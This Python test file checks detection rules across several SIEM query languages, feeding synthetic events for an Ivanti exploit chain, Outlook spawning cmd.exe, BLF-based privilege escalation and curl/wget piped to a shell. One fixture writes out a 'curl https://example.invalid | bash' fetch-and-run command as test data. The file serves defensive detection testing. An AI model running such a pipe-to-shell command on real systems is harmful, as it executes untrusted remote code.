"""Offline regression checks for audited source fields, windows and event roles."""
import json
import re

from common import ROOT, catalog, load, matches, source
from events import ID, TIME, columns, correlate, normalize, unpack


def seconds(token):
    return int(token[:-1]) * {'s': 1, 'm': 60, 'h': 3600, 'd': 86400}[token[-1]]


def check_sources(rows):
    schema = json.loads((ROOT / 'translations/udm_subset.json').read_text())
    for family, row in rows.items():
        text = (ROOT / row['YARA-L']).read_text(encoding='utf8')
        code = '\n'.join(line for line in text.splitlines() if not line.lstrip().startswith('//'))
        paths = set(re.findall(r'\$\w+\.([\w.]+)', code))
        unknown = paths - schema['paths'].keys()
        assert not unknown, (family, 'review new UDM paths', unknown)
        for field, literal in re.findall(r'\$\w+\.([\w.]+)\s*!?=\s*"([^"]+)"', code):
            if field in schema['literals']:
                assert literal in schema['literals'][field], (family, field, literal)
        suppression = re.search(r'suppression_window\s*=\s*(\d+[smhd])', code)
        if suppression:
            window = re.search(r'\bover\s+(\d+[smhd])', code)
            assert window and seconds(suppression[1]) > seconds(window[1]), family


def check_roles(rows):
    family = 'ivanti_connect_secure_chain'
    docs = load(rows[family])
    keys = set(columns(docs))
    login = {ID: 'a', TIME: 1, 'metadata.vendor_name': 'Ivanti', 'metadata.event_type': 'USER_LOGIN',
             'principal.ip': '192.0.2.1', 'target.ip': '192.0.2.2'}
    flow = {ID: 'b', TIME: 2, 'network.direction': 'OUTBOUND', 'metadata.event_type': 'NETWORK_CONNECTION',
            'principal.ip': '192.0.2.2', 'target.ip': '198.51.100.1', 'target.port': 8443}

    def alerts(first, second):
        events = [unpack(normalize(source(docs[0]), event, keys)) for event in (first, second)]
        return list(correlate(family, docs, events))

    assert alerts(login, flow)
    assert not alerts(login, {**flow, 'principal.ip': login['principal.ip']})
    assert not alerts(login, {**flow, 'target.port': 53})
    assert not alerts(login, {**flow, 'target.ip': ''})
    assert alerts({**login, 'metadata.event_type': 'STATUS_UPDATE', 'principal.ip': flow['principal.ip'],
                   'target.ip': '192.0.2.3'}, flow)
    for kind, expected in [('NETWORK_CONNECTION', 'device'), ('USER_CREATION', 'account-host')]:
        event = {ID: 'x', TIME: 1, 'metadata.event_type': kind, 'principal.hostname': 'device',
                 'target.hostname': 'account-host'}
        assert unpack(normalize('udm.normalized', event, {'device_join.hostname'}))[1]['device_join.hostname'] == expected


def check_processes(rows):
    launch = {'metadata.event_type': 'PROCESS_LAUNCH', 'principal.hostname': 'workstation',
              'principal.process.file.full_path': r'C:\Apps\OUTLOOK.EXE',
              'target.process.file.full_path': r'C:\Windows\cmd.exe'}
    doc = load(rows['email_outlook_spawning_script_interpreter'])[0]
    assert matches(doc, launch)
    assert not matches(doc, {**launch, 'target.process.file.full_path': 'notcmd.exe'})
    doc = load(rows['linux_curl_wget_pipe_to_shell'])[0]
    for tail, expected in [('| /usr/bin/bash', True), ('| dash', True), ('| sha256sum', False)]:
        assert matches(doc, {**launch, 'target.process.command_line': 'curl https://example.invalid ' + tail}) == expected



def check_contracts(rows):
    from native import plan_for
    from common import roles
    for family, row in rows.items():
        docs = load(row)
        for doc in roles(docs):
            d = doc['detection']
            unused = set(d) - {'condition'} - set(re.findall(r'\b\w+\b', d['condition']))
            assert not unused, (family, unused)
        if len(docs) > 1:
            text = (ROOT / row['YARA-L']).read_text(encoding='utf8')
            span = plan_for(family, docs)['window']
            assert re.search(r'\bover\s+' + span + r'\b', text.split('  match:')[1]), family
        if not row['CQL']:
            continue
        s1 = (ROOT / row['S1QL']).read_text(encoding='utf8')
        for pattern in re.findall(r'(?i)\bRegExp\s+"([^"]+)"', s1):
            re.compile(pattern)
        cql = (ROOT / row['CQL']).read_text(encoding='utf8')
        for body in (s1, cql):
            code = '\n'.join(x for x in body.splitlines() if not x.startswith('//'))
            code = re.sub(r'=/(?:\\.|[^/\\])*/i?|"[^"]*"', '', code)
            depth = 0
            for char in code:
                depth += (char == '(') - (char == ')')
                assert depth >= 0, family
            assert depth == 0, family
        if len(docs) > 1 and docs[-1]['correlation']['type'] == 'event_count':
            minimum = docs[-1]['correlation']['condition']['gte']
            assert 'slidingTimeWindow(' in cql and f'span={span}' in cql, family
            assert f'hits >= {minimum}' in cql and f'{minimum} matching events' in s1, family
            mde = (ROOT / 'mde-kql' / row['Category'] / (family + '.kql')).read_text(encoding='utf8')
            assert 'distinct Timestamp, DeviceId, DeviceName, ReportId' in mde, family
            assert f'Prior > Timestamp - {span}' in mde and f'Attempts >= {minimum}' in mde, family


def check_field_types():
    from dialect_checks import check
    event = {ID: 'a', TIME: 1, 'target.port': '0443', 'network.sent_bytes': '120000000',
             'ref.a': 'false', 'ref.b': 'unknown', 'ref.c': None}
    row = normalize('udm.normalized', event, event)
    _, body = unpack(row)
    assert body['target.port'] == 443 and row['d_target_port'] == '443'
    assert body['network.sent_bytes'] == 120000000 and body['ref.a'] is False
    assert 'ref.b' not in body and 'd_ref_c' not in row
    try:
        normalize('udm.normalized', {**event, 'target.port': True}, event)
    except ValueError:
        pass
    else:
        raise AssertionError('Boolean port accepted')
    doc = {'detection': {'present': {'UserId|exists': True}, 'condition': 'present'}}
    assert not matches(doc, {'UserId': ''}) and matches(doc, {'UserId': 'user'})
    query = 'index=detections sourcetype=dac:normalized\n| where d_source != ""\n| table _time d_source d_body'
    check('spl', query, set())
    try:
        check('spl', query.replace('!=', '!'), set())
    except AssertionError:
        pass
    else:
        raise AssertionError('Stray operator accepted')


def check_privilege(rows):
    family = 'windows_blf_write_and_system_shell'
    docs = load(rows[family])
    user, child = 'principal.user.userid', 'target.user.userid'
    file = {ID: '1', TIME: 1, 'principal.hostname': 'pc', 'metadata.event_type': 'FILE_CREATION',
            'target.file.full_path': r'C:\Temp\sample.blf', user: 'systematic'}
    shell = {ID: '2', TIME: 300, 'principal.hostname': 'pc', 'metadata.event_type': 'PROCESS_LAUNCH',
             'target.process.file.full_path': 'cmd.exe', user: 'alice', child: 'S-1-5-18'}

    def alert(a, b):
        return list(correlate(family, docs, [(source(docs[0]), a), (source(docs[1]), b)]))

    for key in (family, 'windows_defender_bluehammer_redsun_lpe'):
        query = (ROOT / 'mde-kql/windows-endpoint' / (key + '.kql')).read_text(encoding='utf8')
        assert 'coalesce(AccountSid, AccountName)' in query
        assert 'coalesce(InitiatingProcessAccountSid, InitiatingProcessAccountName)' in query
        assert 'join kind=inner (writes) on DeviceId' in query
        assert 'abs(Timestamp - WriteTime) < 5m' in query
        assert 'FolderPath endswith FileName' not in query
    assert alert(file, shell)
    assert not alert({**file, user: ''}, shell)
    assert not alert(file, {**shell, ID: file[ID]})
    assert not alert({**file, user: r'NT AUTHORITY\SYSTEM'}, shell)
    assert not alert(file, {**shell, user: 'SYSTEM', child: 'alice'})
    assert not alert(file, {**shell, TIME: 301})
    assert not alert(file, {**shell, 'principal.hostname': 'other'})


if __name__ == '__main__':
    rows = catalog()
    check_contracts(rows)
    check_field_types()
    check_privilege(rows)
    key = 'storage_mass_writes_secondary_drive'
    docs = load(rows[key])
    events = [(source(docs[0]), {ID: str(i), TIME: i, 'principal.hostname': 'device',
               'metadata.event_type': 'FILE_CREATION', 'target.file.full_path': r'E:\example'})
              for i in range(50)]
    assert list(correlate(key, docs, events))
    assert not list(correlate(key, docs, events[:-1] + [events[-2]]))
    check_sources(rows)
    check_roles(rows)
    check_processes(rows)
    print(len(rows), 'source schemas and windows checked. Device and process fixtures passed.')
